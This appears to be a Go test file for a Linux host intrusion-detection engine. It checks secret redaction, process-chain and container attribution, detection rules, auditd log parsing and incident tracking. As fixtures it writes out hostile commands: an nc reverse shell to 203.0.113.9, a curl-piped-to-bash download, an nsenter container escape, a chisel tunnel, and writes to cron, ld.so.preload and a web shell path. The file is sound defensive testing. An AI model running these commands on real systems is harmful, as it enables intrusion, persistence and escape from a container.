package behavior

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"mtime.com/linux_Sentinel_Sec/internal/fsutil"
	"mtime.com/linux_Sentinel_Sec/internal/model"
)

func TestRedact(t *testing.T) {
	cases := []struct {
		in, wantSub string
		wantNot     string
	}{
		{`mysql -uroot -pSecret123 -e "show databases"`, "-p***", "Secret123"},
		{`curl -H "Authorization: Bearer abc.def.ghi" http://x`, "Authorization: Bearer ***", "abc.def.ghi"},
		{`app --password=hunter2 --token tok123`, "--password=***", "hunter2"},
		{`DB_PASSWORD=topsecret ./run.sh`, "DB_PASSWORD=***", "topsecret"},
		{`bash -c "echo aGVsbG8gd29ybGQhISEhISEhISEhISEhISEhISEhISEhISEhISEhISEhISEhISEhISEhISEhISEhISEhISEhISE="`, "***<", "aGVsbG8"},
	}
	for _, c := range cases {
		got := Redact(c.in)
		if !strings.Contains(got, c.wantSub) {
			t.Errorf("Redact(%q) = %q，应包含 %q", c.in, got, c.wantSub)
		}
		if strings.Contains(got, c.wantNot) {
			t.Errorf("Redact(%q) = %q，不应包含明文 %q", c.in, got, c.wantNot)
		}
	}
	if got := Redact("nginx: worker process"); got != "nginx: worker process" {
		t.Errorf("正常命令不应被改写: %q", got)
	}
}

func TestEngineGraveyardChain(t *testing.T) {
	dir := t.TempDir()
	addProc(t, dir, 1, 0, 0, "systemd", "/sbin/init", 10)
	addProc(t, dir, 100, 1, 33, "nginx", "nginx: master process", 20)
	addProc(t, dir, 101, 100, 33, "nginx", "nginx: worker process", 21)
	root := fsutil.NewRoot(dir)
	eng := NewEngineWithHost("host-1")
	if evs := eng.Observe(root, time.Now()); len(evs) != 0 {
		t.Fatalf("首轮不应产生事件: %+v", evs)
	}

	// 第二轮：worker(101) 退出，新出现 bash(102) 且父进程是已退出的 101。
	// 墓碑应还原 nginx → bash 的父链并定位到服务进程。
	// 通过重写目录模拟：删除 101 的 proc 文件，加入 102。
	removeProc(t, dir, 101)
	addProc(t, dir, 102, 101, 33, "bash", "bash -c id", 500)
	evs := eng.Observe(root, time.Now())
	if len(evs) != 1 || evs[0].Rule != "BEH-001" {
		t.Fatalf("父进程退出后仍应通过墓碑还原调用链并触发 BEH-001: %+v", evs)
	}
	if len(evs[0].Chain) < 2 || evs[0].Chain[len(evs[0].Chain)-1].Comm != "bash" {
		t.Fatalf("进程链不完整: %+v", evs[0].Chain)
	}
	if evs[0].Proc == nil || evs[0].Proc.HostID != "host-1" || evs[0].Proc.PID != 102 || evs[0].Proc.StartTime != 500 {
		t.Fatalf("ProcessKey 应带 HostID/PID/StartTime: %+v", evs[0].Proc)
	}
	if evs[0].EventID == "" {
		t.Fatalf("事件应有 EventID")
	}
}

func TestEnginePIDReuse(t *testing.T) {
	dir := t.TempDir()
	addProc(t, dir, 1, 0, 0, "systemd", "/sbin/init", 10)
	root := fsutil.NewRoot(dir)
	eng := NewEngineWithHost("h")
	eng.Observe(root, time.Now())

	// 同一 PID 800，先是一个正常进程。
	addProc(t, dir, 800, 1, 0, "sleep", "sleep 10", 100)
	if evs := eng.Observe(root, time.Now()); len(evs) != 0 {
		t.Fatalf("正常进程不应产生事件: %+v", evs)
	}
	// 该 PID 退出后，被复用为反弹 Shell 进程（StartTime 不同）。
	removeProc(t, dir, 800)
	addProc(t, dir, 800, 1, 0, "nc", "nc -e /bin/sh 203.0.113.9 4444", 200)
	evs := eng.Observe(root, time.Now())
	if len(evs) != 1 || evs[0].Rule != "BEH-006" {
		t.Fatalf("PID 复用后新进程应被当作新进程检查: %+v", evs)
	}
	if evs[0].Proc == nil || evs[0].Proc.StartTime != 200 {
		t.Fatalf("ProcessKey 应使用新的 StartTime: %+v", evs[0].Proc)
	}
}

func TestEngineContainerAttribution(t *testing.T) {
	dir := t.TempDir()
	cid := strings.Repeat("a", 64)
	addProc(t, dir, 1, 0, 0, "systemd", "/sbin/init", 10)
	addProc(t, dir, 100, 1, 33, "nginx", "nginx: master process", 20)
	writeFile(t, dir, "proc/100/cgroup", "0::/system.slice/docker-"+cid+".scope\n")
	addProc(t, dir, 102, 100, 33, "bash", "sh -c curl http://x/a.sh | bash", 30)
	writeFile(t, dir, "proc/102/cgroup", "0::/system.slice/docker-"+cid+".scope\n")

	root := fsutil.NewRoot(dir)
	eng := NewEngineWithHost("host-1")
	eng.Observe(root, time.Now())
	evs := eng.Observe(root, time.Now())
	// 第二轮无新进程；重置后直接静态验证容器内派生。
	if len(evs) != 0 {
		t.Fatalf("无新进程不应产生事件: %+v", evs)
	}
	snap := Collect(root, 0)
	enrichContainer(root, snap)
	evs = Evaluate(snap)
	if len(evs) != 1 {
		t.Fatalf("应产生 1 条容器内派生事件，实际 %d: %+v", len(evs), evs)
	}
	ev := evs[0]
	if ev.Rule != "BEH-012" || ev.Pattern != "BEH-001" {
		t.Fatalf("容器内服务派生应使用 BEH-012（pattern=BEH-001）: %+v", ev)
	}
	if ev.Container == nil || ev.Container.ID != cid || ev.Container.Runtime != "docker" {
		t.Fatalf("事件应带容器归属: %+v", ev.Container)
	}
}

func TestEscapeAndTunnelRules(t *testing.T) {
	snap := &Snapshot{At: time.Now(), Procs: map[int]Proc{1: {PID: 1, Comm: "systemd"}}}
	p := Proc{PID: 900, PPID: 1, Comm: "nsenter", Cmdline: "nsenter --target 1 --mount --uts --ipc --net --pid", UID: 0}
	snap.Procs[900] = p
	if ev := evalNewProc(snap, p, time.Now()); ev == nil || ev.Rule != "BEH-018" || ev.Severity != model.Critical {
		t.Fatalf("nsenter 应触发 BEH-018: %+v", ev)
	}
	p = Proc{PID: 901, PPID: 1, Comm: "chisel", Cmdline: "chisel client 1.2.3.4:8080 R:socks", UID: 0}
	snap.Procs[901] = p
	if ev := evalNewProc(snap, p, time.Now()); ev == nil || ev.Rule != "BEH-019" {
		t.Fatalf("chisel 应触发 BEH-019: %+v", ev)
	}
}

func TestEvaluateFileEvent(t *testing.T) {
	now := time.Now()
	mk := func(comm, path, op string, ok bool) model.FileEvent {
		return model.FileEvent{EventID: "x", Time: now, Proc: model.ProcessKey{PID: 100}, UID: 0, Comm: comm, Exe: "/usr/sbin/" + comm, Path: path, Operation: op, Success: ok, Source: "auditd"}
	}
	// 服务进程写持久化文件 → BEH-021
	evs := EvaluateFileEvent(mk("nginx", "/etc/cron.d/evil", "create", true), "h")
	if len(evs) != 1 || evs[0].Rule != "BEH-021" {
		t.Fatalf("服务进程写敏感文件应触发 BEH-021: %+v", evs)
	}
	// 普通进程写持久化文件 → BEH-028
	evs = EvaluateFileEvent(mk("curl", "/etc/ld.so.preload", "open_write", true), "h")
	if len(evs) != 1 || evs[0].Rule != "BEH-028" {
		t.Fatalf("非服务进程写持久化文件应触发 BEH-028: %+v", evs)
	}
	// Web 目录落地脚本 → BEH-027
	evs = EvaluateFileEvent(mk("php-fpm", "/var/www/html/shell.php", "create", true), "h")
	if len(evs) != 1 || evs[0].Rule != "BEH-027" {
		t.Fatalf("Web 目录写入脚本应触发 BEH-027: %+v", evs)
	}
	// 普通进程写 /etc/passwd → BEH-030
	evs = EvaluateFileEvent(mk("bash", "/etc/passwd", "open_write", true), "h")
	if len(evs) != 1 || evs[0].Rule != "BEH-030" {
		t.Fatalf("敏感路径被异常进程写入应触发 BEH-030: %+v", evs)
	}
	// 包管理器写入属于正常 → 无事件
	if evs := EvaluateFileEvent(mk("dpkg", "/etc/passwd", "open_write", true), "h"); len(evs) != 0 {
		t.Fatalf("包管理器写入不应告警: %+v", evs)
	}
	// 失败的操作/只读操作 → 无事件
	if evs := EvaluateFileEvent(mk("nginx", "/etc/cron.d/evil", "create", false), "h"); len(evs) != 0 {
		t.Fatalf("失败的文件操作不应告警: %+v", evs)
	}
	if evs := EvaluateFileEvent(mk("nginx", "/etc/passwd", "read", true), "h"); len(evs) != 0 {
		t.Fatalf("只读操作不应告警: %+v", evs)
	}
}

func TestEvaluateNetEvent(t *testing.T) {
	now := time.Now()
	mk := func(comm, ip string, port int, container *model.ContainerRef) model.NetEvent {
		return model.NetEvent{EventID: "n", Time: now, Proc: model.ProcessKey{PID: 200}, Comm: comm, Exe: "/usr/bin/" + comm, Proto: "tcp", RemoteIP: ip, RemotePort: port, Direction: "outbound", Success: true, Container: container, Source: "auditd"}
	}
	// bash 反连可疑端口 → BEH-014 Critical
	evs := EvaluateNetEvent(mk("bash", "203.0.113.9", 4444, nil), "h")
	if len(evs) != 1 || evs[0].Rule != "BEH-014" || evs[0].Severity != model.Critical {
		t.Fatalf("bash 反连可疑端口应触发 BEH-014: %+v", evs)
	}
	// 服务进程外联非业务端口 → BEH-022
	evs = EvaluateNetEvent(mk("nginx", "203.0.113.9", 4444, nil), "h")
	if len(evs) != 1 || evs[0].Rule != "BEH-022" {
		t.Fatalf("服务进程异常外联应触发 BEH-022: %+v", evs)
	}
	// 服务进程连接数据库业务端口 → 正常
	if evs := EvaluateNetEvent(mk("nginx", "10.0.0.5", 3306, nil), "h"); len(evs) != 0 {
		t.Fatalf("业务端口外联不应告警: %+v", evs)
	}
	// 环回/内网自身不告警
	if evs := EvaluateNetEvent(mk("nginx", "127.0.0.1", 4444, nil), "h"); len(evs) != 0 {
		t.Fatalf("环回地址不应告警: %+v", evs)
	}
}

func TestProcStateWatcher(t *testing.T) {
	dir := t.TempDir()
	addProc(t, dir, 100, 1, 33, "nginx", "nginx: worker process", 20)
	writeFile(t, dir, "proc/100/status", "Name:\tnginx\nPPid:\t1\nUid:\t33\t33\t33\t33\nCapEff:\t0000000000000000\n")
	writeFile(t, dir, "proc/100/maps", "7f0000000000-7f0000001000 r-xp 00000000 00:00 0 \n7f0000001000-7f0000002000 r-xp 00000000 00:00 0 /usr/lib/libc.so.6\n")
	root := fsutil.NewRoot(dir)
	w := NewProcStateWatcher()
	// 首次观察：已有可执行匿名映射 → 立即 BEH-024；系统库作为基线。
	evs := w.Observe(root, "h", time.Now())
	if !hasRule(evs, "BEH-024") {
		t.Fatalf("首次发现可执行匿名映射应触发 BEH-024: %+v", evs)
	}
	// 新增可疑目录 .so → BEH-023
	writeFile(t, dir, "proc/100/maps", "7f0000000000-7f0000001000 r-xp 00000000 00:00 0 \n7f0000001000-7f0000002000 r-xp 00000000 00:00 0 /usr/lib/libc.so.6\n7f0000003000-7f0000004000 r-xp 00000000 00:00 0 /tmp/evil.so\n")
	evs = w.Observe(root, "h", time.Now())
	if !hasRule(evs, "BEH-023") {
		t.Fatalf("加载 /tmp 下动态库应触发 BEH-023: %+v", evs)
	}
	// 身份变化 → BEH-025
	writeFile(t, dir, "proc/100/status", "Name:\tnginx\nPPid:\t1\nUid:\t0\t0\t0\t0\nCapEff:\t0000003fffffffff\n")
	evs = w.Observe(root, "h", time.Now())
	if !hasRule(evs, "BEH-025") {
		t.Fatalf("服务进程身份变化应触发 BEH-025: %+v", evs)
	}
}

func hasRule(evs []model.BehaviorEvent, rule string) bool {
	for _, e := range evs {
		if e.Rule == rule {
			return true
		}
	}
	return false
}

func TestParseAuditLog(t *testing.T) {
	log := strings.Join([]string{
		`type=SYSCALL msg=audit(1700000000.123:101): arch=c000003e syscall=59 success=yes exit=0 a0=7f a1=7f a2=7f a3=7f ppid=100 pid=200 auid=0 uid=33 gid=33 euid=33 exe="/usr/bin/curl" key="sentinel_exec"`,
		`type=EXECVE msg=audit(1700000000.123:101): argc=3 a0="curl" a1="-s" a2="http://x/a.sh"`,
		`type=CWD msg=audit(1700000000.123:101): cwd="/var/www"`,
		// nginx 写 /etc/cron.d/x
		`type=SYSCALL msg=audit(1700000001.000:102): arch=c000003e syscall=257 success=yes exit=3 a0=ffffff9c a1=7f a2=241 a3=1b6 ppid=1 pid=300 auid=0 uid=0 gid=0 euid=0 exe="/usr/sbin/nginx" key="sentinel_file"`,
		`type=PATH msg=audit(1700000001.000:102): item=0 name="/etc/cron.d/x" inode=123 nametype=CREATE`,
		// 只读打开不应产生文件事件
		`type=SYSCALL msg=audit(1700000002.000:103): arch=c000003e syscall=257 success=yes exit=3 a0=ffffff9c a1=7f a2=0 a3=1b6 ppid=1 pid=301 uid=0 gid=0 euid=0 exe="/usr/bin/cat" key="sentinel_file"`,
		`type=PATH msg=audit(1700000002.000:103): item=0 name="/etc/passwd" inode=124 nametype=NORMAL`,
		// bash connect 1.2.3.4:4444
		`type=SYSCALL msg=audit(1700000003.000:104): arch=c000003e syscall=42 success=yes exit=0 a0=3 a1=7f a2=16 a3=0 ppid=1 pid=400 uid=0 gid=0 euid=0 exe="/bin/bash" key="sentinel_net"`,
		`type=SOCKADDR msg=audit(1700000003.000:104): saddr=0200115C01020304`,
	}, "\n")
	execs, files, nets := ParseAuditLog([]byte(log))
	if len(execs) != 1 {
		t.Fatalf("应解析 1 条 execve，实际 %d", len(execs))
	}
	e := execs[0]
	if e.Proc.PID != 200 || e.PPID != 100 || e.Comm != "curl" || e.Cmdline != "curl -s http://x/a.sh" || e.Cwd != "/var/www" {
		t.Fatalf("execve 解析错误: %+v", e)
	}
	if len(files) != 1 {
		t.Fatalf("应解析 1 条文件事件（只读打开被过滤），实际 %d: %+v", len(files), files)
	}
	f := files[0]
	if f.Path != "/etc/cron.d/x" || f.Comm != "nginx" || f.Operation != "create" || !f.Success || f.Proc.PID != 300 {
		t.Fatalf("文件事件解析错误: %+v", f)
	}
	if len(nets) != 1 {
		t.Fatalf("应解析 1 条 connect，实际 %d", len(nets))
	}
	n := nets[0]
	if n.RemoteIP != "1.2.3.4" || n.RemotePort != 4444 || n.Comm != "bash" || n.Direction != "outbound" {
		t.Fatalf("connect 解析错误: %+v", n)
	}
	// 解析出的文件事件套规则 → BEH-021（nginx 写 cron）
	evs := EvaluateFileEvents(files, "h")
	if len(evs) != 1 || evs[0].Rule != "BEH-021" {
		t.Fatalf("audit 文件事件应触发 BEH-021: %+v", evs)
	}
	evs = EvaluateNetEvents(nets, "h")
	if len(evs) != 1 || evs[0].Rule != "BEH-014" {
		t.Fatalf("audit connect 应触发 BEH-014: %+v", evs)
	}
}

// ---------------- 入侵节点聚合与状态机 ----------------

func mkNodeEvent(rule, kind string, sev model.Severity, chain []model.ProcNode, c *model.ContainerRef, target string, t time.Time) model.BehaviorEvent {
	var proc *model.ProcessKey
	comm := ""
	if len(chain) > 0 {
		last := chain[len(chain)-1]
		proc = &model.ProcessKey{HostID: "h1", PID: last.PID, StartTime: 1}
		comm = last.Comm
	}
	ev := model.BehaviorEvent{
		EventID:   EventID(rule, "", model.ProcessKey{HostID: "h1", PID: pidOf(proc)}, t),
		Time:      t,
		Rule:      rule,
		Kind:      kind,
		Severity:  sev,
		BaseScore: 30,
		Score:     ScoreOf(rule, sev),
		Title:     rule + " title",
		Target:    target,
		Chain:     chain,
		Container: c,
		Proc:      proc,
		Comm:      comm,
	}
	return ev
}

func pidOf(k *model.ProcessKey) int {
	if k == nil {
		return 0
	}
	return k.PID
}

func TestIncidentAggregationAndStates(t *testing.T) {
	t0 := time.Date(2026, 12, 28, 10, 0, 0, 0, time.Local)
	cont := &model.ContainerRef{ID: "cid1", ShortID: "cid1", Name: "web", Runtime: "docker", Key: "docker|web"}
	tr := NewIncidentTracker("", "h1", "host1", DefaultIncidentOptions())

	chain1 := []model.ProcNode{{PID: 100, Comm: "nginx"}, {PID: 102, Comm: "bash"}}
	e1 := mkNodeEvent("BEH-001", "entry", model.Critical, chain1, cont, "pid=102 bash", t0)
	nodes := tr.Feed([]model.BehaviorEvent{e1}, t0, true)
	if len(nodes) != 1 {
		t.Fatalf("应生成 1 个入侵节点: %+v", nodes)
	}
	n := nodes[0]
	if n.State != model.StateOpen || n.EntryRule != "BEH-001" {
		t.Fatalf("新节点状态/入口错误: %+v", n)
	}
	if n.ServiceProc == nil || n.ServiceProc.Comm != "nginx" {
		t.Fatalf("应定位服务进程 nginx: %+v", n.ServiceProc)
	}
	if n.Container == nil || n.Container.Key != "docker|web" {
		t.Fatalf("应带容器逻辑身份: %+v", n.Container)
	}
	if !strings.Contains(n.CorrelationKey, "docker|web") {
		t.Fatalf("CorrelationKey 应含容器逻辑身份: %s", n.CorrelationKey)
	}
	firstID := n.IncidentID

	// 同一攻击链的后续行为（bash → curl）：应追加到同一节点并转 ongoing。
	chain2 := []model.ProcNode{{PID: 100, Comm: "nginx"}, {PID: 102, Comm: "bash"}, {PID: 103, Comm: "curl"}}
	e2 := mkNodeEvent("BEH-002", "entry", model.High, chain2, cont, "pid=103 curl", t0.Add(5*time.Second))
	nodes = tr.Feed([]model.BehaviorEvent{e2}, t0.Add(5*time.Second), true)
	if len(nodes) != 1 || nodes[0].IncidentID != firstID {
		t.Fatalf("同链后续行为应聚合到同一节点: %+v", nodes)
	}
	if nodes[0].State != model.StateOngoing || len(nodes[0].Signals) != 2 {
		t.Fatalf("应转 ongoing 且保留 2 个信号: state=%s signals=%d", nodes[0].State, len(nodes[0].Signals))
	}

	// 超时无后续行为 + 采集完整 → quiet（不是 closed）。
	nodes = tr.Feed(nil, t0.Add(20*time.Minute), true)
	if len(nodes) != 1 || nodes[0].State != model.StateQuiet {
		t.Fatalf("无后续行为应转 quiet: %+v", nodes)
	}
	// 采集不完整 → unknown，且不得 closed。
	nodes = tr.Feed(nil, t0.Add(25*time.Minute), false)
	if len(nodes) != 1 || nodes[0].State != model.StateUnknown {
		t.Fatalf("采集不完整应转 unknown: %+v", nodes)
	}
	if n2, _ := tr.Get(firstID); n2.State == model.StateClosed {
		t.Fatalf("采集不完整不得关闭节点")
	}
	// 采集恢复 → 回到 quiet。
	nodes = tr.Feed(nil, t0.Add(30*time.Minute), true)
	if len(nodes) != 1 || nodes[0].State != model.StateQuiet {
		t.Fatalf("采集恢复后应回到 quiet: %+v", nodes)
	}

	// 同一容器下午再次被攻击（不同时间、新入口事件）→ 新的独立 Incident，同一 CorrelationKey。
	cont2 := &model.ContainerRef{ID: "cid2", ShortID: "cid2", Name: "web", Runtime: "docker", Key: "docker|web"} // 容器重建：实例 ID 变、逻辑身份不变
	chain3 := []model.ProcNode{{PID: 500, Comm: "nginx"}, {PID: 502, Comm: "sh"}}
	e3 := mkNodeEvent("BEH-001", "entry", model.Critical, chain3, cont2, "pid=502 sh", t0.Add(4*time.Hour))
	nodes = tr.Feed([]model.BehaviorEvent{e3}, t0.Add(4*time.Hour), true)
	if len(nodes) != 1 {
		t.Fatalf("第二次攻击应产生 1 个新节点: %+v", nodes)
	}
	if nodes[0].IncidentID == firstID {
		t.Fatalf("同一容器不同时间的两次攻击应是两个独立 Incident")
	}
	if nodes[0].CorrelationKey != n.CorrelationKey {
		t.Fatalf("重建后同一逻辑容器应共享 CorrelationKey: %s vs %s", nodes[0].CorrelationKey, n.CorrelationKey)
	}

	// 同一指纹重复发生：保留每次 EventID，Count 增长。
	rep1 := mkNodeEvent("BEH-006", "behavior", model.Critical, chain3, cont2, "pid=502 sh", t0.Add(4*time.Hour+10*time.Second))
	rep2 := mkNodeEvent("BEH-006", "behavior", model.Critical, chain3, cont2, "pid=502 sh", t0.Add(4*time.Hour+20*time.Second))
	tr.Feed([]model.BehaviorEvent{rep1}, t0.Add(4*time.Hour+10*time.Second), true)
	tr.Feed([]model.BehaviorEvent{rep2}, t0.Add(4*time.Hour+20*time.Second), true)
	got, _ := tr.Get(nodes[0].IncidentID)
	ids := map[string]bool{}
	for _, s := range got.Signals {
		ids[s.EventID] = true
	}
	if len(ids) != len(got.Signals) || got.Count < 2 {
		t.Fatalf("重复事件应保留每次 EventID: count=%d signals=%d unique=%d", got.Count, len(got.Signals), len(ids))
	}

	// 人工关闭后，无新信号的状态更新不得重新打开。
	tr.MarkClosed(nodes[0].IncidentID, "admin", "已处置", t0.Add(4*time.Hour+30*time.Second))
	tr.Feed(nil, t0.Add(4*time.Hour+40*time.Second), true)
	if g, _ := tr.Get(nodes[0].IncidentID); g.State != model.StateClosed {
		t.Fatalf("已关闭节点不应被无新信号的状态更新覆盖: %s", g.State)
	}
	// 关闭后（聚合窗口内）出现新行为 → 重新打开同一节点。
	newEv := mkNodeEvent("BEH-018", "entry", model.Critical, chain3, cont2, "pid=502 nsenter", t0.Add(4*time.Hour+50*time.Second))
	tr.Feed([]model.BehaviorEvent{newEv}, t0.Add(4*time.Hour+50*time.Second), true)
	if g, _ := tr.Get(nodes[0].IncidentID); g.State != model.StateOngoing {
		t.Fatalf("关闭后出现新行为应重新打开: %s", g.State)
	}
}

func TestIncidentPersistence(t *testing.T) {
	dir := t.TempDir()
	path := dir + "/incidents.json"
	t0 := time.Now()
	tr := NewIncidentTracker(path, "h1", "host1", DefaultIncidentOptions())
	chain := []model.ProcNode{{PID: 10, Comm: "nginx"}, {PID: 11, Comm: "bash"}}
	ev := mkNodeEvent("BEH-001", "entry", model.Critical, chain, nil, "pid=11 bash", t0)
	nodes := tr.Feed([]model.BehaviorEvent{ev}, t0, true)
	if len(nodes) != 1 {
		t.Fatalf("应生成节点")
	}
	id := nodes[0].IncidentID
	tr2 := NewIncidentTracker(path, "h1", "host1", DefaultIncidentOptions())
	got, ok := tr2.Get(id)
	if !ok || got.IncidentID != id || len(got.Signals) != 1 {
		t.Fatalf("重载后应保留节点与信号: ok=%v node=%+v", ok, got)
	}
}

func removeProc(t *testing.T, dir string, pid int) {
	t.Helper()
	base := dir + "/proc/" + itoa(pid)
	if err := os.RemoveAll(base); err != nil {
		t.Fatal(err)
	}
}

func TestAuditTailer(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "audit.log")
	if err := os.WriteFile(path, []byte("type=SYSCALL msg=audit(1700000000.000:1): syscall=59 pid=1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	tl := NewAuditTailer(path)
	if !tl.Available() {
		t.Fatalf("audit 日志应可用")
	}
	// 首次 Poll 从文件末尾开始，不回放历史日志。
	if execs, files, nets, err := tl.Poll(); err != nil || len(execs)+len(files)+len(nets) != 0 {
		t.Fatalf("首次 Poll 不应回放历史: execs=%d files=%d nets=%d err=%v", len(execs), len(files), len(nets), err)
	}
	// 追加一条 execve（含未写完的半行）。
	newData := `type=SYSCALL msg=audit(1700000100.000:201): arch=c000003e syscall=59 success=yes exit=0 a0=0 a1=0 a2=0 a3=0 ppid=1 pid=500 uid=0 gid=0 euid=0 exe="/usr/bin/id" key="sentinel_exec"` + "\n" +
		`type=EXECVE msg=audit(1700000100.000:201): argc=1 a0="id"` + "\n" + `type=SYSCALL msg=audit(1700000101.000:202): syscall=59 pid=501`
	f, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = f.WriteString(newData)
	f.Close()
	execs, _, _, err := tl.Poll()
	if err != nil || len(execs) != 1 || execs[0].Proc.PID != 500 || execs[0].Cmdline != "id" {
		t.Fatalf("应解析出 1 条新增 execve: execs=%+v err=%v", execs, err)
	}
	// 半行未写完，下次仍不应产生事件。
	if execs, _, _, _ := tl.Poll(); len(execs) != 0 {
		t.Fatalf("未写完的半行不应被解析: %+v", execs)
	}
}
